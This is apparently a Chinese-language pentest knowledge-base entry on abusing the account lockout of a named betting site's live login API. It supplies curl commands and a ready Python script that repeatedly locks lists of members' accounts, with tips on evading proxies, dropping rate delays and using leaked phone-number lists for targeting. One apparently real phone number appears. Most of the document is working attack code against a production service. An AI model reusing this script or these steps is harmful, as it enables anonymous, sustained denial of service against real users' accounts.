# casino-api /api/center/login：3 次错密码 → 账号级 10 分钟硬锁定（可被匿名滥用为定向 DoS）

## 0. 前置条件
- 入口：`https://casino-api.bangbet.com/api/center/login`（POST，JSON）
- **零凭据**：无 Cookie / Authorization / token / 时间戳签名头，也**没有验证码**（登录流程不经过 checkCode）
- 已知目标手机号：`<国家码><本地号>`，不带 `+`，本例 `254` + 9 位（肯尼亚），加纳为 `256`
- 网络：casino-api 有两条边（CloudFront 公网 / AWS GA+ALB 按 Host 复用 vhost），任一可通；
  执行机有系统代理时必须 `--noproxy '*'`，否则拿到的是代理页，body 不是 JSON，判据全废
- 无需换 IP、换 UA、换 device.udid —— 锁定键是账号

## 1. 判据表（HTTP 恒 200，只看 body 的 result/info）

| result | info（原文） | 含义 |
|---|---|---|
| `1001` | `The password is incorrect. Please try again.` | 口令错，账号存在，**计数 +1** |
| `1016` | `You've entered the wrong password too many times. Please try again 10 minutes later.` | **已锁定 10 分钟**，正确口令同样进不来 |
| `1005` | `Phone number not registered.` | 号码未注册（此时不消耗锁定计数） |
| `104`  | `Illegal operation 104.` | 号码格式非法（带 `+`、带前导 0、位数不足） |

阈值实测：第 1/2/3 次 = 1001，第 4 次起 = 1016（即 3 次失败后锁，第 4 次起被拒），窗口 600s。

## 2. 最小复现（制造锁定）

```bash
H=https://casino-api.bangbet.com
NUM=254XXXXXXXXX          # 已注册会员号码
UDID=7f3a11aa-bbbb-cccc-dddd-eeeeeeeeeeee

for i in 1 2 3 4 5; do
  echo "--- attempt $i"
  curl -sk --noproxy '*' -X POST "$H/api/center/login" \
    -H 'Content-Type: application/json' \
    -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
    -d "{\"account\":\"$NUM\",\"device\":{\"udid\":\"$UDID\"},\"password\":\"WrongPass1\",\"platform\":3,\"channel\":\"\",\"loginChannel\":\"\"}"
  echo
done
```

期望输出：

```
--- attempt 1
{"result":1001,"info":"The password is incorrect. Please try again.",...}
--- attempt 2
{"result":1001,...}
--- attempt 3
{"result":1001,...}
--- attempt 4
{"result":1016,"info":"You've entered the wrong password too many times. Please try again 10 minutes later.",...}
--- attempt 5
{"result":1016,...}
```

此时**受害者拿正确口令登录也一样返回 1016**。

## 3. 证明锁定维度是账号、不是 IP / 设备

同一出口 IP、同一 UA、同一 udid，立刻换一个账号：

```bash
curl -sk --noproxy '*' -X POST "$H/api/center/login" \
  -H 'Content-Type: application/json' \
  -d '{"account":"254101928899","device":{"udid":"7f3a11aa-bbbb-cccc-dddd-eeeeeeeeeeee"},"password":"WrongPass1","platform":3,"channel":"","loginChannel":""}'
# {"result":1001,"info":"The password is incorrect. Please try again.",...}
```

仍为 1001 → 第一账号的 1016 不是 IP/设备维度计数。这条对照是判定"可批量锁不同账号"的关键，别省。

## 4. 批量持续性拒绝（按号码清单轮询）

```python
#!/usr/bin/env python3
# python3 lock_dos.py https://casino-api.bangbet.com numbers.txt [rounds]
# 每账号每轮发 4 次错误口令，使其落进 10 分钟锁窗；轮间隔 < 600s 即可维持长期锁定
import sys, time, requests

BASE = sys.argv[1] if len(sys.argv) > 1 else "https://casino-api.bangbet.com"
PATH = sys.argv[2] if len(sys.argv) > 2 else "numbers.txt"
ROUNDS = int(sys.argv[3]) if len(sys.argv) > 3 else 1
UDID = "7f3a11aa-bbbb-cccc-dddd-eeeeeeeeeeee"

S = requests.Session()
S.trust_env = False                     # 等价 curl --noproxy '*'
S.headers.update({
    "Content-Type": "application/json",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                  "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
})

def hit(n):
    body = {"account": n, "device": {"udid": UDID}, "password": "WrongPass1",
            "platform": 3, "channel": "", "loginChannel": ""}
    r = S.post(BASE + "/api/center/login", json=body, timeout=10)
    try:
        j = r.json()
    except Exception:
        return n, None, "NON_JSON", r.text[:60].replace("\n", " ")
    return n, j.get("result"), j.get("info"), ""

nums = [l.strip() for l in open(PATH) if l.strip()]
for rd in range(ROUNDS):
    for n in nums:
        for _ in range(4):                      # 3 次计数 + 1 次触发拒绝
            n, res, info, extra = hit(n)
        print(f"round={rd} {n}\t{res}\t{info}", flush=True)
        time.sleep(0.5)                         # 礼貌值；实测无 429，可压到 0
    if rd + 1 < ROUNDS:
        time.sleep(480)                         # < 600s，保持锁窗不断
```

判读：某个号码首次打印为 `1016` 即已锁死 10 分钟；下一轮仍打印 1016 说明锁窗被续上。

## 5. 与枚举面联动（为什么这条不是纯理论）
1. `bet-api.<brand>.com` 的推荐/榜单接口未鉴权返回真实未打码手机号（见 kb id=1551）；
2. `/api/center/checkUsername` 的 1006/1005 把号码清单收敛成"确认存在的会员"（见 kb id=1556）；
3. 拿这份清单打本接口，即为**定向、可持续的会员登录拒绝服务**，且成本是每账号 4 个 HTTP 请求。
反方向也有用：新号先打 4 次错密码，回 1001/1016 说明账号存在（1016 必然存在；1001 也存在），可作枚举的旁路 oracle——但会顺带把该号锁 10 分钟，做枚举时别用这条，用 checkUsername。

## 6. 常见失败原因 / 坑
1. **拿到代理页或 HTML**：没加 `--noproxy '*'` / requests 没设 `trust_env=False`。
2. **全是 104**：号码格式错——`254`+9 位，不带 `+`、不带前导 0；`country` 与号码段要匹配（ke→254，gh→256）。
3. **全是 1005**：号没注册（锁定不生效，说明计数只在存在的账号上累加）。
4. **以为 1016 是"口令错太多次、还能再试"**：1016 期间正确口令也被拒，这才是危害点；不要拿它当"口令错误"继续爆破。
5. **换 IP 想解锁**：无效，计数键是 account；反之想锁别人也不用换 IP。
6. **和 kb id=1556 的表述冲突**：那条写"login 接口无锁定"，指的是 `checkUsername` / `checkCode` 无锁定、无 429；`/api/center/login` 本身是有 3 次账号级硬锁的，两条不矛盾，实测以本条为准。
7. **CloudFront 地域 403**：打 ALB/GA 边并保持 `Host: casino-api.bangbet.com`，或用 `--resolve` 直连源站。

## 7. 危害边界
- 单账号影响 = 10 分钟无法登录，不涉及接管、不泄露数据 → 单点定级 low；
- 规模化后是"针对特定会员/员工/客服账号的定向可用性打击"，用于干扰提现、客服值班、活动抢购窗口时价值上升，评估时按清单规模与实际业务节奏定级；
- 攻击者自身无成本、无痕迹可归因（匿名、无凭据），防守侧只能靠账号维度计数 + IP/设备维度并行限速 + 锁定状态可观测来缓解。